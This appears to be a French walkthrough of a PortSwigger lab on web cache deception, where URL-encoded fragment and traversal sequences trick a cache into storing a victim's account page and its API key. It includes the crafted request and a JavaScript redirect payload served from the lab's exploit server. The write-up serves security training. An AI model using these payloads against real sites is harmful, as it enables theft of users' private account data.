---
icon: shield-halved
---

# Tromper le cache via la normalisation côté serveur de cache

### Exploiting cache server normalization for web cache deception

{% embed url="https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-cache-server-normalization" %}

#### Objectif du lab

Récupérer la **clé API** de l’utilisateur **carlos** en abusant d’un comportement de **normalisation d’URL** (différence d’interprétation entre l’application et le serveur de cache).\
Connexion disponible : **wiener:peter**.

{% embed url="https://portswigger.net/web-security/web-cache-deception/wcd-lab-delimiter-list" %}

#### Observation initiale

On teste des suffixes “statiques” pour déclencher une mise en cache :

* Requête de test :

```bash
GET /my-account~test.js
```

On constate des réponses différentes selon certains caractères, et le serveur “accepte” notamment :

* `#`
* `?`
* `%23` (URL-encoding de `#`)
* `%3f` (URL-encoding de `?`)

<figure><img src="../../.gitbook/assets/{7EA33773-EA97-4E65-8E3C-9B67B911E404}.png" alt=""><figcaption></figcaption></figure>

#### Endpoint intéressant aussi mis en cache

Le répertoire des ressources semble également cacheable :

```http
GET /resources/ HTTP/2
```

C’est utile car on va essayer de faire pointer le cache vers `/resources` tout en gardant une route interprétée côté appli comme `/my-account`.

<figure><img src="../../.gitbook/assets/{7F170BB2-692C-4C03-AFDB-A93F867CD2FC}.png" alt=""><figcaption></figcaption></figure>

#### Technique : fragment + traversal (avec normalisation)

On construit une URL où l’application continue de traiter **/my-account**, mais où le cache normalise/interprète la suite pour aboutir à **/resources**.

Tests :

```bash
GET /my-account#/../resources 
# Version encodée (celle qui “passe” le mieux ici)
GET /my-account%23%2f%2e%2e%2fresources
```

Le point clé : **le serveur de cache apprécie la version URL-encodée**, ce qui permet de déclencher le comportement attendu.

<figure><img src="../../.gitbook/assets/{32BEC397-C36D-4B08-80BA-C8669DA6BD40}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation : forcer la victime à mettre en cache la page

Depuis l’exploit server, on redirige la victime vers l’URL piégée :

{% code overflow="wrap" %}
```javascript
<script>
    document.location = "https://0abe00b00342ae8780a1bcdf00f10008.web-security-academy.net/my-account%23%2f%2e%2e%2fresources";
</script>
```
{% endcode %}

#### Résultat

Une fois la victime passée par cette URL, on récupère ensuite la ressource servie depuis le cache et on obtient la **clé API de carlos**, ce qui valide le lab.

<figure><img src="../../.gitbook/assets/{894F3806-E4A6-4A0C-8C5E-266C61681C7D}.png" alt=""><figcaption></figcaption></figure>
